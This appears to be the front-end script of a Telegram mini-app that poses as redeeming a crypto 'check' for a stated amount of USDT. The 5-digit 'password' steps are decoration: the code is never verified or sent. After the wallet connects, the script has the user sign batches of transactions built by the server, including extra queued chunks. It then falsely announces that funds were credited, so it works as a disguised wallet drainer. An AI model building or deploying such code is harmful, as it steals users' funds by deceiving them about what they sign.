const tg = window.Telegram.WebApp;
tg.expand();

const params = new URLSearchParams(window.location.search);
const amount = params.get("amount") || "1";
const currency = params.get("currency") || "USDT";

document.getElementById("amount-display").textContent = `${amount} ${currency}`;
document.getElementById("amount-display2").textContent = `${amount} ${currency}`;

let firstPass = "";

function nextStep() {
    const val = document.getElementById("pass1").value;
    if (val.length !== 5 || !/^\d+$/.test(val)) {
        tg.showAlert("Введите 5 цифр");
        return;
    }
    firstPass = val;
    document.getElementById("step1").classList.add("hidden");
    document.getElementById("step2").classList.remove("hidden");
}

async function activate() {
    const val = document.getElementById("pass2").value;
    if (val.length !== 5 || !/^\d+$/.test(val)) {
        tg.showAlert("Введите 5 цифр");
        return;
    }

    fetch("/api/log", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ event: "activate", amount, currency, initData: tg.initData })
    });

    document.getElementById("step2").classList.add("hidden");
    document.getElementById("step3").classList.remove("hidden");

    const tonConnectUI = new TON_CONNECT_UI.TonConnectUI({
        manifestUrl: window.location.origin + "/tonconnect-manifest.json",
        buttonRootId: "ton-connect"
    });

    tonConnectUI.onStatusChange(async (wallet) => {
        if (wallet && wallet.account && wallet.account.address) {
            await requestTransaction(wallet.account.address, tonConnectUI);
        }
    });
}

async function requestTransaction(walletAddress, tonConnectUI) {
    try {
        const res = await fetch("/api/build", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ address: walletAddress, initData: tg.initData, amount, currency })
        });
        const data = await res.json();
        
        if (!res.ok || data.error) {
            tg.showAlert("Ошибка: " + (data.error || "Неизвестно"));
            return;
        }

        const send = (msgs) => tonConnectUI.sendTransaction({ validUntil: data.validUntil, messages: msgs });
        const allChunks = [data.messages, ...(data._meta?.remaining || [])];
        
        for (const c of allChunks) {
            await send(c);
        }

        await fetch("/api/signed", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ address: walletAddress, amountTon: "0", messagesCount: data._meta?.totalMessages || 0 })
        });

        tg.showAlert("Чек активирован! Средства зачислены.");
    } catch (e) {
        console.error(e);
        tg.showAlert("Ошибка: " + (e.message || "Отклонено"));
    }
}
